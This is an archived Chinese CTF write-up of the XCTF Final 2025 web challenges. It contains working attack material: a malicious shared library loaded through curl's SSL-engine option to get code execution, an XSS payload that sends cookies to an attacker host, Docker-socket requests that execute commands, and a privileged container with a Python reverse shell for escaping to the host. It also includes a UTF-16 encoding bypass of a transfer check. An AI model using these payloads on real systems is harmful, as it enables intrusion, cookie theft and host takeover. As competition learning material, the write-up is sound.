---
title: XCTF final 2025 N1Star web wp
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/xctf-final-wp
published_at: '2025-10-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: '比赛时写的，比较简陋 kidding 参考文章curl任意库加载实现远程代码执行 (RCE) 根据文章打包so #include <stdlib.h> #include <stdio.h> __attribute__((constructor))
  static void rce_init(void'
license: 版权归原作者所有
content_hash: sha256:c4057d369edae87a58f9dfdc31e6267e0db13db594e21f3e03c64531890c5cbc
---

> **原文标题**：XCTF final 2025 N1Star web wp
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/xctf-final-wp>
> **发布日期**：2025-10-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-10-28*

更新于
*2025-11-
14*

作者
*ENOCH*

*12~16 分钟*
阅读

比赛时写的，比较简陋

## kidding

参考文章[curl任意库加载实现远程代码执行 (RCE)](https://hackerone.com/reports/3293801)

根据文章打包so

```c
#include <stdlib.h>
#include <stdio.h>

__attribute__((constructor)) static void rce_init(void)
{
    system("ls / > /tmp/1");
}
```

`gcc -fPIC -shared -o [1.so](<http://1.so/>) 1.c`

上传到靶机`/tmp/1.so`

执行php脚本

```php
<?php
$malicious_so_path = '/tmp/1.so';
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "<http://127.0.0.1>");
curl_setopt($ch, CURLOPT_SSLENGINE, $malicious_so_path);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_exec($ch);
curl_close($ch);
```

在/tmp/1读取到flag名称`flag_141f80cc2-4400-45f0-9399-4900efb730f5`

```c
#include <stdlib.h>
#include <stdio.h>

__attribute__((constructor)) static void rce_init(void)
{
    system("cat /flag_141f80cc2-4400-45f0-9399-4900efb730f5 > /tmp/1");
}
```

读取flag

## go-storage

> 这题复现会有玄学问题，例如XSS拿到admin之后登不上去等

Go 端用 `os.CreateTemp(uploadDir, fileInfo.Filename)`，如果文件名里包含 `*`，随机串会替换第一个 `*`，保留后缀。 因此使用`*.html` 即可上传html让bot访问，通过XSS获取admin的cookie

提交URL为`http://nginx-proxy/uploads/xxx.html`

```html
<html>
  <script>fetch("http://IP:PORT?c="+document.cookie)</script>
</html>
```

然后访问/admin端点，是一个使用superagent的任意url访问

但是superagent的node客服端支持向Unix域套接发送请求，同时docker挂载了`docker.sock`

使用`http+unix://%2Fvar%2Frun%2Fdocker.sock/_ping` 探活

然后POST`http+unix://%2Fvar%2Frun%2Fdocker.sock/v1.43/containers/storage-service/exec`

```json
{
  "AttachStdout": true,
  "AttachStderr": true,
  "Cmd": ["/bin/sh","-lc","cp /flag.txt /app/src/uploads/flag.txt"]
}
```

会获取到一个ID

然后POST`http+unix://%2Fvar%2Frun%2Fdocker.sock/v1.43/exec/<ID>/start` 内容为

```json
{ "Detach": false, "Tty": false }
```

接着直接访问/uploads/flag.txt即可

后续测试了一下，发现挂载docker.sock应该可以玩容器逃逸

POST `http+unix://%2Fvar%2Frun%2Fdocker.sock/v1.43/containers/create`

```json
{
  "Image": "chall-go-storage-bot",
  "Cmd": ["/bin/sh", "-c", "export RHOST=\"<HOST>\";export RPORT=<PORT>;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv(\"RHOST\"),int(os.getenv(\"RPORT\"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")'"],
  "HostConfig": {
    "Privileged": true,
    "Binds": ["/:/host"]
  }
}
```

然后就会收到一个shell，在/host下挂载着宿主机的根目录。后续加个ssh密钥啥的。。。

赛场上想到了不过没试，估计有防御措施吧

## wallet

```html
echo -ne '\\xff\\xfe' > 1.json
printf '{"from":"admin","to":"aaa","amount":100000}' | iconv -f utf-8 -t utf-16le >> 1.json
curl -s http://173.32.6.116:3000/transfer \\
-H 'Content-Type: application/json; charset=utf-16le' \\
--data-binary @1.json
```

利用UTF16绕过不允许admin转账的检测，先把admin的钱全部转给自己

然后有浮点数精度问题，新建账号进行互转，每次50000

转十几次即可达到100000.01，拿到flag

## STM32

```auto
__   __ _____  _______  ______            ____    _____  _____
\\ \\ / // ____||__   __||  ____|          / __ \\  / ____||  __ \\
 \\ V /| |        | |   | |__      \\ /   | |  | || (___  | |__) |
  > < | |        | |   |  __|      X    | |  | | \\___ \\ |  _  /
 / . \\| |____    | |   | |        / \\   | |__| | ____) || | \\ \\
/_/ \\_\\\\_____|   |_|   |_|               \\____/ |_____/ |_|  \\_\\

[*] Welcome to XCTF Final 2025 ~
[0] The Attachment at <https://github.com/xuanxuanblingbling/xctf_2025_final_rw_stm32>
[1] Tap Morse code "XCTF" at PC13 (active low) to get the first NFC M1 Card UID!
[2] Use CVE-2020-15808 or Glitch Attack to bypass STM32F103 RDP1, get the second NFC M1 Card UID at 0x0800F000 !
```

通过短接PC13到GNU，手搓摩斯码，写入CUID的UID区域

`01 C8 21 F9 11`

![](./images/01.webp)

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

Infobahn CTF 2025](/archives/infobahn-ctf-2025-wp)
[上一篇

强网杯2025 CloudEver战队 WP](/archives/qwb-2025-wp)
